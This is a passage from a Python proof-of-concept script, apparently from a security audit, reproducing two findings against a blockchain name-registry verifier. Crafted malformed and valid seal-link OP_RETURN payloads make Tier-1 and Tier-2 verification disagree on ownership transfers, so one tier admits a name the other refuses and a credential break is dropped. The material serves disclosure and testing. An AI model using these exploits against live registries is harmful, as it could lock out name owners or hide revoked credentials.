        "names": {name: {
            "registration": reg_op,
            "updates": [
                {"block_hash": upds_brick[0]["block_hash"], "confirmed_height": 1, "firstupdate_self_funded": True, "op": "NAME_FIRSTUPDATE", "output_script_hex": tx0["vout"][0]["script_pubkey"].hex(), "owner_policy": p1_pol, "txid": tx0["txid"], "vout": 0},
                {"block_hash": upds_brick[1]["block_hash"], "confirmed_height": 2, "op": "NAME_UPDATE", "opreturn_hex": bad_slnk.hex(), "output_script_hex": tx1["vout"][0]["script_pubkey"].hex(), "owner_policy": p2_pol, "prev_input": {"sighash_bytes": [1], "txid": tx0["txid"], "vout": 0, "witness_policy": p1_pol}, "txid": tx1["txid"], "vout": 0},
                {"block_hash": upds_brick[2]["block_hash"], "confirmed_height": 3, "op": "NAME_UPDATE", "output_script_hex": tx2["vout"][0]["script_pubkey"].hex(), "owner_policy": p2_pol, "prev_input": {"sighash_bytes": [1], "txid": tx1["txid"], "vout": 0, "witness_policy": p2_pol}, "txid": tx2["txid"], "vout": 0},
            ],
        }},
        "txs": {
            tx0["txid"]: {"block_hash": upds_brick[0]["block_hash"], "confirmed_height": 1, "outputs": {}},
            tx1["txid"]: {"block_hash": upds_brick[1]["block_hash"], "confirmed_height": 2, "opreturn_hex": bad_slnk.hex(), "outputs": {}},
            tx2["txid"]: {"block_hash": upds_brick[2]["block_hash"], "confirmed_height": 3, "outputs": {}},
        },
    }
    nrec_t1, err_t1 = v_reg.resolve_name(name, sv.ChainView(ch_t1), expected_owner_policy=p2_pol)

    # EXPLOIT 2B: Valid 0x0b(log_seal) co-sent on SIGHASH_ALL rotation P1 -> P2: Tier-2 records it, Tier-1 DROPS it!
    brk_rot = {
        "genesis": gen_hash, "h_c": 1,
        "issuer": {"name": name, "registration": reg_op},
        "name_input": {"txid": tx0["txid"], "vout": 0},
        "role": "log_seal", "type": "seallink-credential-break/1",
    }
    op_0b_rot = sl.encode_opreturn(0x0B, sl.signing_digest(brk_rot).hex(), h_c=1)
    page_0b, _ = _build_3step_tier2([op_0b_rot])
    r_t2_0b = v_reg.verify_tier2_name_history_page(page_0b, p2_pol, current_time=now_t)
    t2_u1 = r_t2_0b.details["verified_updates"][1]

    ch_t1_0b = copy.deepcopy(ch_t1)
    ch_t1_0b["names"][name]["updates"][1]["opreturn_hex"] = op_0b_rot.hex()
    ch_t1_0b["txs"][tx1["txid"]]["opreturn_hex"] = op_0b_rot.hex()
    nrec_t1_0b, err_t1_0b = v_reg.resolve_name(name, sv.ChainView(ch_t1_0b), expected_owner_policy=p2_pol)
    t1_0b_count = len(nrec_t1_0b.get("_credential_breaks", []))

    print("[H-02 - Tier-1 / Tier-2 SPEC-02 §3.3 Ownership-Transfer SLNK Split-Brain]")
    print(f"  Control (clean P1->P2 transfer in Tier-2):     {r_t2_ctrl.verdict}")
    print(f"  2A Malformed SLNK on transfer:                 Tier-1 err={err_t1} (ADMIT) vs Tier-2={r_t2_brick.verdict}/{r_t2_brick.refusal_code} (BRICKED!)")
    print(f"  2B Valid 0x0b on P1->P2 rotation:              Tier-2 slnk_frame={t2_u1.get('slnk_frame', {}).get('action')} (owner_authored={t2_u1['owner_authored']}) vs Tier-1 breaks={t1_0b_count} (DROPPED!)")

    assert err_t1 is None and r_t2_brick.verdict == "REFUSE" and r_t2_brick.refusal_code == "TICKET_PROOF_INVALID"
    assert r_t2_0b.verdict == "ADMIT" and t2_u1["owner_authored"] is False and t2_u1["slnk_frame"]["action"] == "0x0b"
    assert err_t1_0b is None and t1_0b_count == 0


if __name__ == "__main__":
    attack_h01_cold_observer_trusted_log_heads_brick_and_global_skip()
    attack_h02_tier1_vs_tier2_ownership_transfer_slnk_splitbrain()
    print("POC_05_REPRODUCED_OK")
